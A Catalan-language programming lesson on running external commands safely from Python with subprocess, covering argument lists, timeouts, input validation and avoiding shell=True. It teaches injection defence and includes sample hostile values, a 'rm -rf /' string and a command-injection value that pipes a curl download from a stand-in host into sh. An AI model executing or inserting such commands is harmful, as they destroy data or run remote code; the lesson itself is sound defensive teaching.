# L4 · Executar ordres

!!! abstract "En 1 minut"
    `subprocess.run` amb una **llista**, mai amb un text i `shell=True`. És la diferència entre passar una dada i passar una ordre.

## La manera bona

```python
>>> import subprocess, sys
>>> r = subprocess.run(['echo', 'hola; rm -rf /'], capture_output=True, text=True, timeout=10, check=True)
>>> r.stdout
'hola; rm -rf /\n'

```

El punt i coma és una lletra més. No s'ha executat res.

| Opció | Per què |
| --- | --- |
| Llista | Cada element és **un** argument, digui el que digui |
| `timeout=` | Una ordre penjada penja el teu guió |
| `check=True` | Si falla, excepció. Sense, continua com si res |
| `capture_output`, `text` | La sortida, com a text |

## La manera dolenta

```python
subprocess.run(f'ping -c 1 {equip}', shell=True)      # NO
```

Si `equip` és `10.0.0.1; curl http://203.0.113.9/x | sh`, s'executa tot. `os.system()` és el mateix problema.

!!! danger "🔒 La llista no ho atura tot"
    Si `equip` és `-f`, `ping` ho llegeix com una **opció**. Comprova que sigui el que esperes abans de passar-ho:

    ```python
    >>> import ipaddress
    >>> ipaddress.ip_address('10.0.0.1').compressed
    '10.0.0.1'
    >>> ipaddress.ip_address('-f')
    Traceback (most recent call last):
    ...
    ValueError: '-f' does not appear to be an IPv4 or IPv6 address

    ```

    Moltes ordres accepten `--` per dir «aquí s'acaben les opcions».

## I si necessito una canonada?

Gairebé sempre és millor fer el filtre a Python:

```python
r = subprocess.run(['ss', '-tlnH'], capture_output=True, text=True, check=True, timeout=10)
ports = {l.split()[3].rpartition(':')[2] for l in r.stdout.splitlines()}
```

## Abans d'executar, mira si cal

| Volies executar | Python ja ho té |
| --- | --- |
| `ls`, `cp`, `mkdir` | `pathlib`, `shutil` |
| `sha256sum` | `hashlib` |
| `curl` | `urllib.request` |
| `date` | `datetime` |
| `hostname` | `socket.gethostname()` |

Menys ordres, menys coses que canvien entre sistemes i cap injecció possible.

## Comprova què has après

??? question "Quan és acceptable shell=True?"
    Quan el text és fix, escrit per tu, sense cap dada de fora. I fins i tot llavors, una llista sol ser més clara.

??? question "Què passa si oblides check=True?"
    Una ordre que falla no diu res: el guió continua i dona per feta una cosa que no ho està.
